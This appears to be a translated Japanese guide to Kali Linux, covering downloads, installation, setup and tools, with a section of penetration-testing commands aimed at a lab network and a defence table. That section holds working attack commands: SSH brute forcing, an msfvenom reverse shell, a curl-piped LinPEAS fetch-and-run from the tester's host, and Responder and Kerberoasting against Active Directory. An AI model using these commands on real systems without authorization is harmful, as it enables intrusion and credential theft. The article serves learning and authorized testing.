---
title: Kali Linuxとは？ダウンロード・インストール・使い方
description: Kali Linuxの用途とダウンロードする版の選び方、VirtualBox・USBへの入れ方、nmapなど基本ツールの使い方をステップごとに解説します。
image: /kali-linux-distribuzione-pentest-ethical-hacking.webp
draft: false
date: 2027-01-01
categories:
  - guides-resources
subcategories:
  - concetti
tags:
  - Kali Linux
  - Penetration Testing
  - Ethical Hacking
  - Offensive Security
  - Security Tools
slug: kali-linux
keyword: kali linux
ai_label: translated
---
Kali Linuxは、Debianベースの無料のLinuxディストリビューションで、Offensive Securityがペネトレーションテスト、フォレンジック解析、セキュリティ研究のために開発しています。最初の一歩は、構築済みの仮想マシンを使うことです。ダウンロードし、VirtualBoxかVMwareで開いて、`kali` / `kali` でログインします。デスクトップには2 GBのRAMで足りますが、Burp Suiteも使うなら8 GBがおすすめです。以下のコマンドは、2026年12月31日時点で最新のKali 2026.4を対象にしています。

## Kali Linuxとは？何ができる？

Kali Linuxは、セキュリティ検査のツールを一つのシステムにまとめたものです。2013年にBackTrackの後継として生まれ、OSCP、OSEP、OSWEといった資格を運営する同じ組織が開発を続けています。用途は次のとおりです：

- ペネトレーションテスト：所有者の許可を得て、ネットワーク、Webアプリケーション、システムを検査します。
- 脆弱性診断：弱点を見つけて分類します。
- **フォレンジック解析とリバースエンジニアリング**：ディスク、メモリ、プログラムを調べます。
- **CTFと学習**：HackTheBoxやTryHackMeなどのプラットフォームで使います。

Kali Linuxは普段使いのシステムとしては作られていません。開発者も、Linuxに慣れていない人には勧めていません。それでも、仮想マシンで使い、先にLinuxの基本コマンドを覚えれば、始めることはできます。

危険性を含め、先に知っておきたいことは3つです：

- **インストールと使用は合法です。** ただし、他人のシステムに許可なく攻撃することは犯罪です。日本では不正アクセス禁止法が該当します。
- **匿名にはなりません。** IPアドレスは隠れません。
- **Kaliを使うだけでハッカーになれるわけではありません。** ツールを選び、結果を理解するのは、あくまで使う人の役目です。

> 必ず自分のシステム、検証環境、または書面による許可を得たシステムでのみ、これらのツールを使ってください。

## Kali Linuxのダウンロード：どのバージョンを選ぶか

ダウンロードは必ず[公式サイト](https://www.kali.org/get-kali/)からにしてください。初めてなら **Virtual Machines** を選び、ディスクにインストールするなら **Installer** 版のKali Linux ISOを取得します。

| 使う場所 | ダウンロードするもの | 事前に知っておくこと |
| --- | --- | --- |
| VirtualBox、VMware、Hyper-V | Virtual Machines | 初めて使うなら、これが適しています |
| PCのディスク | 64ビット版のISO Installer | 20 GB必要です。ガイド付きインストールはディスクの内容を消去します |
| USBメモリ | ISO Live Boot | 永続化を設定しないと、再起動で変更が消えます |
| Windows、VirtualBoxなし | WSL用のKali | Wi-Fiへの攻撃はできません |
| AppleシリコンのMac | ARM64版のISO Installer | UTMなどの仮想マシンで動かします |
| Raspberry Pi | 使用するモデル用のARMイメージ | 16 GB以上のmicroSDに書き込みます |
| Androidスマートフォン | Kali NetHunter | 機能はrootの有無によって変わります |

使用する前に、ISOが壊れていないか確認してください。LinuxとmacOSでは：

```bash
shasum -a 256 kali-linux-2026.4-installer-amd64.iso
```

Windowsでは：

```cmd
certutil -hashfile kali-linux-2026.4-installer-amd64.iso sha256
```

結果は、公式サイトに記載されたハッシュ値と完全に一致する必要があります。1文字でも違えば、ファイルをダウンロードし直してください。ハッシュ一覧自体もKali公式のものか確認するには、署名を検証します。公式の鍵をインポート済みであれば、`gpg --verify SHA256SUMS.gpg SHA256SUMS` の結果が「Good signature」と表示されるはずです。

## Kali Linuxのインストール方法

### VirtualBoxとVMware：構築済みの仮想マシン

1. アーカイブを7-Zipで展開します。
2. VirtualBoxでは **追加**を押して `.vbox` ファイルを選びます。VMwareでは **Open a Virtual Machine** を押して `.vmx` ファイルを選びます。
3. 少なくとも2 GBのRAMを割り当てます。
4. 起動し、ユーザー `kali`、パスワード `kali` でログインします。
5. スナップショットを作成します。何か壊しても、1分で戻れます。

仮想マシンが起動しない場合は、BIOSで仮想化（Intel VT-xまたはAMD-V）を有効にしてください。画面に問題がある場合は、3Dアクセラレーションをオフにします。

仮想マシンでWi-Fiのテストを行うには、モニターモードとパケットインジェクションに対応したUSBアダプターが必要です。

### Kali Linux Live：USBで持ち運べる版

8 GB以上のUSBメモリが必要です。中身は消去されます。Etcherを開き、**Flash from file** でLive版のISOを選び、**Select target** でUSBメモリを指定して、**Flash!** を押します。そのあと再起動し、起動メニューでUSBメモリを選びます。パソコンが受け付けない場合は、ファームウェア設定でSecure Bootをオフにしてください。

ファイルや設定を残すには、別に永続化用のパーティションを作成する必要があります。起動時に **Live USB Persistence** を選びます。

### WindowsにKali Linuxをインストールするにはどうすればいいですか？

WSLを使えば、Windowsの中にKaliを入れられます。まず、PowerShellを管理者として開きます：

```powershell
wsl --install --distribution kali-linux
```

PCを再起動してください。最初の起動時に、ユーザー名とパスワードを作成します。システムは最小構成なので、ツールはあとからメタパッケージで追加します。まずはターミナルから使い、デスクトップも必要なら、WSL 2ではWin-KeXが使えます：

```bash
sudo apt update
sudo apt install -y kali-win-kex
kex --win -s
```

### DockerでKali Linuxを使う

Dockerがあれば、1つのコマンドで数秒でKaliのターミナルを開けます：

```bash
docker run --tty --interactive kalilinux/kali-rolling
```

イメージはほぼ空の状態です。コンテナの中で必要なツールを入れてください。例えば、`apt update && apt -y install kali-linux-headless` などです。簡単なテストをターミナルで行うには十分です。デスクトップ、Wi-Fi、完全な検証環境には、仮想マシンのほうが適しています。

### ディスクへのインストールとWindowsとのデュアルブート

先にファイルを別の場所に保存してください。パーティションの誤操作で、すべてが消えることがあります。Windowsも残すには、高速スタートアップをオフにし、少なくとも20 GBの空き容量を確保して、Installerで最も大きな連続領域を使うガイド付きオプションを選びます。Kaliのカーネルは署名されていないため、Secure Bootはオフにする必要があります。GRUBの画面で質問されたら、ディスクを指定してください。この手順を飛ばすと、Kaliは起動しません。

### Kali Linuxの日本語化と日本語入力

日本語専用のISOはなく、日本語入力の仕組みも最初からは入っていません。インストーラーの最初の画面で言語を選んでください。すでに準備された仮想マシンではキーボードがUS配列なので、次のように変更します：

```bash
sudo dpkg-reconfigure keyboard-configuration
sudo dpkg-reconfigure locales
```

2つ目のメニューで `ja_JP.UTF-8` を選び、再起動します。日本語を入力するには、`fcitx5-mozc` をインストールし、フォント `fonts-noto-cjk` も入れてから再起動します。

### MacでKali Linuxを使う

Appleチップを搭載したMacでは、UTMで仮想マシンを作成し、**Virtualize** を選んで、ARM64版のISO Installerを使います。Intelプロセッサーの場合は、PC向けの64ビットイメージを使います。

### AndroidとスマートフォンでのKali NetHunter

| エディション | 必要なもの | 得られるもの |
| --- | --- | --- |
| Rootless | rootは不要 | ターミナル、Kaliのパッケージ、デスクトップ |
| Lite | root化したスマートフォン | さらに、NetHunterアプリとデータベース付きのMetasploit |
| フル版 | 機種に合ったrootとカーネル | さらに、Wi-Fiインジェクションと、スマートフォンをキーボードに偽装するHID攻撃 |

まずはRootlessから始めてください。rootなしで動作し、保証も失われません。手順は[NetHunterのドキュメント](https://www.kali.org/docs/nethunter/)にあります。一方、rootはセキュリティ保護を弱め、保証を失わせる場合があります。

## Kali Linuxの使い方：最初にやること

### 初期パスワードと更新

初期パスワード `kali` は公開されています。すぐに変更してから、システムを更新してください。

```bash
passwd
sudo apt update && sudo apt -y full-upgrade
```

定期的に更新しますが、テストの途中では行わないでください。使っているバージョンを確認するには：

```bash
grep VERSION /etc/os-release
```

2026.4版は2026年12月24日に公開され、カーネル7.2と新しいツールが5つ含まれています。すでにKaliを使っているなら、新しいISOは不要で、更新コマンドだけで十分です。

### 足りないツールをインストールする

メタパッケージは、ツールのグループを一度にインストールします。WSLでは、まず既定のものから始めてください：

```bash
sudo apt install -y kali-linux-default
```

1つのカテゴリだけ入れたい場合は、`kali-tools-web`、`kali-tools-passwords`、`kali-tools-wireless`、`kali-tools-forensics` を使います。`kali-linux-everything` は避けてください。容量を大量に使い、更新も遅くなります。

## Kali Linuxのツール一覧：各段階で何を使うか

ツール名ではなく、「何を知りたいか」から考えてください。順序はCyber Kill Chainの攻撃段階に沿っています。

- **何が公開されているか？** [Nmap](/ja/articles/nmap/) はホストとポートを調べ、[Shodan](/ja/articles/shodan/) はインターネット上ですでに見えているものを表示します。
- **既知の脆弱性はあるか？** OpenVASと[Nessus](/ja/articles/nessus/) が自動スキャンで探します。結果は必ず検証してください。NessusはKaliのリポジトリには含まれていないため、Tenableの公式サイトからダウンロードします。
- **Webアプリは安全か？** [Burp Suite](/ja/articles/burp-suite/) はリクエストの確認と改ざんに使い、SQLmap はSQLインジェクションの検証に使います。
- **パスワードは持ちこたえるか？** [Hashcat](/ja/articles/hashcat/) と John the Ripperはハッシュを解析し、Hydra はネットワークサービスへのログインを試します。
- **脆弱性は悪用できるか？** Metasploit Framework はエクスプロイトとペイロードを集めています。
- **ネットワークにはどんな通信が流れているか？** [Wireshark](/ja/articles/wireshark/) はトラフィックを解析します。Bettercap と Ettercap は検証環境でman-in-the-middle攻撃を再現します。
- **アクセス後にどこまで進めるか？** Impacket はWindowsのプロトコルを扱います。NetExec（CrackMapExecの後継）は多数のホストに対して認証情報と権限を一度に確認し、Ligolo-ng と ProxyChains は内部ネットワークに到達します。
- **マシンで何が起きたか？** Autopsyがディスクを、Volatility 3 がメモリを調べます。
- **バイナリは何をするか？** GhidraとGDBはリバースエンジニアリングに使います。

## Kali Linuxのコマンド：ペネトレーションテストを段階ごとに

ここでは、最初の接触から内部ネットワークまでの流れを紹介します。`192.0.2.10` が標的、`192.0.2.50`が自分のKaliです。ご自身の環境のアドレスに置き換えてください。練習用のマシンは、意図的に脆弱にしてあるものを使い、VirtualBoxの **Host-only** ネットワーク上に置いて、外部からは届かないようにします。

![スキャンからドメイン掌握まで](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDUxNCIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtLYWxpIHwg5qiZ55qE44Oe44K344OzIHwg44OJ44Oh44Kk44Oz44Kz44Oz44OI44Ot44O844Op44O8JnF1b3Q7LCAmcXVvdDsxICZndDsgMiB8IOODneODvOODiOOBqOOCteODvOODk+OCueOBruOCueOCreODo+ODsyZxdW90OywgJnF1b3Q7MSAmZ3Q7IDIgfCDjgqjjgq/jgrnjg5fjg63jgqTjg4jjgb7jgZ/jga/opovjgaTjgYvjgaPjgZ/jg5Hjgrnjg6/jg7zjg4kmcXVvdDssICZxdW90OzIgJmd0OyAxIHwg44Oq44OQ44O844K544K344Kn44OrJnF1b3Q7LCAmcXVvdDsxICZndDsgMyB8IOODgeOCseODg+ODiOOBruimgeaxgiZxdW90OywgJnF1b3Q7MyAmZ3Q7IDEgfCBIYXNoY2F044Gn6Kmm44GZ44OP44OD44K344OlJnF1b3Q7XV0iPgogIDxkZWZzPgogICAgPG1hcmtlciBpZD0iYXJyb3ciIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZmZmZmYiLz4KICAgIDwvbWFya2VyPgogICAgPG1hcmtlciBpZD0iYXJyb3dSZWQiIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZjAxMDMiLz4KICAgIDwvbWFya2VyPgogIDwvZGVmcz4KICA8cmVjdCB3aWR0aD0iNTYwIiBoZWlnaHQ9IjUxNCIgZmlsbD0iIzZiMDAwMSIvPgogIDxsaW5lIHgxPSIxMDEuMzMzIiB5MT0iMTAwIiB4Mj0iMTAxLjMzMyIgeTI9IjUwMiIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSIyODAiIHkxPSIxMDAiIHgyPSIyODAiIHkyPSI1MDIiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8bGluZSB4MT0iNDU4LjY2NyIgeTE9IjEwMCIgeDI9IjQ1OC42NjciIHkyPSI1MDIiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8cmVjdCB4PSI0Mi4zMDU5IiB5PSIxMTQiIHdpZHRoPSIyOTYuNzIyIiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjE5MC42NjciIHk9IjEzNiIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+MS4g44Od44O844OI44Go44K144O844OT44K544Gu44K544Kt44Oj44OzPC90ZXh0PgogIDxsaW5lIHgxPSIxMDEuMzMzIiB5MT0iMTYzIiB4Mj0iMjc2IiB5Mj0iMTYzIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIzMi42NzU5IiB5PSIxODciIHdpZHRoPSIzMTUuOTgyIiBoZWlnaHQ9IjU4IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjE5MC42NjciIHk9IjIwOSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+Mi4g44Ko44Kv44K544OX44Ot44Kk44OI44G+44Gf44Gv6KaL44Gk44GL44GjPC90ZXh0PgogIDx0ZXh0IHg9IjE5MC42NjciIHk9IjIzMiIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+44Gf44OR44K544Ov44O844OJPC90ZXh0PgogIDxsaW5lIHgxPSIxMDEuMzMzIiB5MT0iMjU5IiB4Mj0iMjc2IiB5Mj0iMjU5IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIxMDAuMDg2IiB5PSIyODMiIHdpZHRoPSIxODEuMTYyIiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjE5MC42NjciIHk9IjMwNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+My4g44Oq44OQ44O844K544K344Kn44OrPC90ZXh0PgogIDxsaW5lIHgxPSIyODAiIHkxPSIzMzIiIHgyPSIxMDUuMzMzIiB5Mj0iMzMyIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIxODkuNDE5IiB5PSIzNTYiIHdpZHRoPSIxODEuMTYyIiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMzc4IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj40LiDjg4HjgrHjg4Pjg4jjga7opoHmsYI8L3RleHQ+CiAgPGxpbmUgeDE9IjEwMS4zMzMiIHkxPSI0MDUiIHgyPSI0NTQuNjY3IiB5Mj0iNDA1IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIxNTIuNjMzIiB5PSI0MjkiIHdpZHRoPSIyNTQuNzM1IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iNDUxIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj41LiBIYXNoY2F044Gn6Kmm44GZ44OP44OD44K344OlPC90ZXh0PgogIDxsaW5lIHgxPSI0NTguNjY3IiB5MT0iNDc4IiB4Mj0iMTA1LjMzMyIgeTI9IjQ3OCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMjAiIHk9IjI0IiB3aWR0aD0iMTYyLjY2NyIgaGVpZ2h0PSI3NiIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMTAxLjMzMyIgeT0iNjkiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPkthbGk8L3RleHQ+CiAgPHJlY3QgeD0iMTk4LjY2NyIgeT0iMjQiIHdpZHRoPSIxNjIuNjY3IiBoZWlnaHQ9Ijc2IiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjY5IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj7mqJnnmoTjg57jgrfjg7M8L3RleHQ+CiAgPHJlY3QgeD0iMzc3LjMzMyIgeT0iMjQiIHdpZHRoPSIxNjIuNjY3IiBoZWlnaHQ9Ijc2IiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSI0NTguNjY3IiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj7jg4njg6HjgqTjg7PjgrPjg7M8L3RleHQ+CiAgPHRleHQgeD0iNDU4LjY2NyIgeT0iODEuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+44OI44Ot44O844Op44O8PC90ZXh0Pgo8L3N2Zz4K)

### スキャン：マシン、ポート、サービスを見つける

```bash
# ネットワーク上で起動しているマシン
sudo nmap -sn 192.0.2.0/24
# すべてのTCPポート、そのあと開いているポートの詳細だけ
sudo nmap -p- -oA ports 192.0.2.10
sudo nmap -sC -sV -p 21,80,445 -oA services 192.0.2.10
# 見つかったバージョン向けの公開エクスプロイト
searchsploit "vsftpd 2.3.4"
```

`-sV` はプログラムとバージョンを特定し、`-sC` は基本的なスクリプトを実行し、`-oA` はすべてをファイルに保存します。searchsploitの結果はあくまで仮説です。ディストリビューションが、バージョン番号を変えずに脆弱性を修正している場合もあります。その他のオプションは[Nmapのガイド](/ja/articles/nmap/)にあります。

### Webサイトへの攻撃

まず隠しページを探し、次にパラメータを試します。単語リストは`/usr/share/seclists`にあり、`sudo apt install seclists`のあとに使えます。

```bash
# 隠しページとフォルダー
ffuf -u http://192.0.2.10/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -e .php,.bak -fc 404
# 危険なファイルと弱い設定
nikto -host http://192.0.2.10
# SQLインジェクション：データベース一覧を、Burp Suiteで保存したリクエストから取得
sqlmap -r request.txt --batch --dbs
```

`.bak` は、データベースのパスワードが入ったPHPファイルのコピーであることが多いです。手動での確認は[Burp Suite](/ja/articles/burp-suite/)で行い、それ以外はSQLmapのガイドを参照してください。

### パスワード攻撃

```bash
# rockyouリストは一度だけ展開します
sudo gunzip /usr/share/wordlists/rockyou.txt.gz
# SSHへのログイン試行、同時に4件まで、正しいパスワードが見つかった時点で停止
hydra -l admin -P /usr/share/wordlists/rockyou.txt -t 4 -f ssh://192.0.2.10
# 取得済みのハッシュ：解析は自分のPCで行う
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --show hashes.txt
```

Hydra は大量のアクセスを発生させ、アカウントをロックすることがあります。先に試行回数の上限を確認してください。John と[Hashcat](/ja/articles/hashcat/) は自分のマシン上で動作するため、標的に気づかれません。

### エクスプロイトとリバースシェル

**リバースシェル**は、標的のマシンから自分に接続してくるターミナルです。ファイルを準備し、待ち受けを開始してから、練習用マシンで実行させます。

```bash
# Linux用ファイル、ポート4444で自分のKaliに接続します
msfvenom -p linux/x64/shell_reverse_tcp LHOST=192.0.2.50 LPORT=4444 -f elf -o shell.elf
# 自分のKaliで待ち受け
nc -lvnp 4444
# 現在のフォルダーをWebで公開し、標的からファイルをダウンロードできるようにします
python3 -m http.server 8000
```

見つけたバージョンにモジュールがあれば、Metasploit がすべて自動で行います。次の順に進めます：`msfconsole -q`、次に`search`、`use`、`set RHOSTS`、最後に`run`。

### 権限昇格：一般ユーザーからrootへ

侵入直後は、ほとんどの場合、一般ユーザーです。標的で次のコマンドを実行すると、rootになる経路を探せます：

```bash
# 自分が誰か、rootとして何を実行できるか
id
sudo -l
# 所有者の権限で動作するプログラム
find / -perm -4000 -type f 2>/dev/null
# 自動チェック：自分のKaliからダウンロードしたLinPEAS
curl http://192.0.2.50:8000/linpeas.sh | sh
```

LinPEASは`sudo apt install peass`で導入でき、`/usr/share/peass/linpeas`に置かれています。そのフォルダーでWebサーバーを起動してください。赤と黄色で、最も可能性の高い経路を示します。

### WindowsとActive Directory

```bash
# ネットワーク上のNetNTLMv2ハッシュの取得
sudo responder -I eth0 -v
# 見つけたユーザーで読める共有フォルダー
nxc smb 192.0.2.0/24 -u user -p 'Password1' --shares
# Kerberoasting：サービスチケットを取得し、あとでHashcatで解析します
impacket-GetUserSPNs lab.local/user:'Password1' -dc-ip 192.0.2.20 -request
# Domain Adminまでの経路図
bloodhound-python -d lab.local -u user -p 'Password1' -ns 192.0.2.20 -c All --zip
# ユーザーがWinRMを使えるなら、リモートターミナル
evil-winrm -i 192.0.2.10 -u user -p 'Password1'
```

この順番は実際の攻撃と同じです。まず一般ユーザーを取得し、次に弱いパスワードのサービスを探し、最後にドメイン管理者までの経路をたどります。各段階には、それぞれのガイドがあります：Responder、Impacket、NetExec（CrackMapExecの後継）。

侵入したマシンから別のネットワークが見える場合は、Ligolo-ng か ProxyChains で入り込めます。最後に、コマンド、時刻、結果を記録してください。記録がなければ、レポートは作成できません。

## Kaliによる攻撃の検知と防御

Kaliそのものをブロックするのではなく、ツールが行う動作を見分けます。それらのツールは、ほかの環境でも動きます。

| 攻撃 | ログで見えるもの | 最初の対策 |
| --- | --- | --- |
| スキャン | 1つの送信元が多くのポートやホストにアクセスする | 公開するサービスを減らし、残りを更新する |
| ブルートフォース | ログイン失敗が多数発生し、その後1件成功する | 多要素認証と試行回数の制限 |
| Web攻撃 | 異常なパラメータとエラーが連続する | アプリケーションの修正とリクエストのフィルタリング |
| Man-in-the-middle | ゲートウェイのMACアドレスが変わる | スイッチでDynamic ARP Inspectionを有効にする |
| NTLMハッシュの取得 | 想定外のLLMNRとNBT-NSへの応答 | Responder が悪用するこの2つのプロトコルを無効にする |

ログは一か所に集め、アラートは許可を得たスキャンで試してください。何も検知されなければ、ルールを修正する必要があります。防御側の練習には **Kali Purple** があります。Suricata、Zeek、Elastic Securityなどのツールを含む、別のISOです。

認証情報やレポートが入っているため、自分のKaliも保護してください。次のコマンドで、待ち受け中のポートと、それを開いているプログラムを表示できます：

```bash
sudo ss -tulpn
```

## Kali Linuxに関するよくある質問

### Kali Linuxは普段使いに適していますか？

できなくはありませんが、おすすめしません。Kaliはテスト用に作られていて、日常の作業向けではありません。自分のシステムはそのままにして、Kaliは仮想マシンで開いてください。

### Kali Linux、Parrot OS、Ubuntuのどれがいいですか？

ペネトレーションテストやOffensive Securityの資格を目指すならKali Linuxです。Parrot OSも似たツールを備え、一般的な用途にも向いています。Linuxを学ぶならUbuntuで十分です。

### メモリ4 GBのパソコンでも足りますか？

USBからのLive起動なら足ります。仮想マシンには少なすぎます。ホストのシステムとメモリを分け合うためです。

### ハッカーは本当にKali Linuxを使っていますか？

ペネトレーションテストやトレーニングではよく使われますが、必須ではありません。同じツールは、ほかのディストリビューションでも動きます。

### プログラミングはできないといけませんか？

始めるだけなら必要ありません。まずはターミナルとネットワークを学んでください。BashやPythonは、チェックを自動化したりエクスプロイトを理解したりするときに役立ちます。

## 出典

- [Kali Linux：公式イメージ、インストール、要件](https://www.kali.org/get-kali/)
- [Kali Linux：リリースノート、対象者、ユーザーとメタパッケージ](https://www.kali.org/docs/introduction/should-i-use-kali-linux/)
- [Kali NetHunter：Android向けエディション](https://www.kali.org/docs/nethunter/)
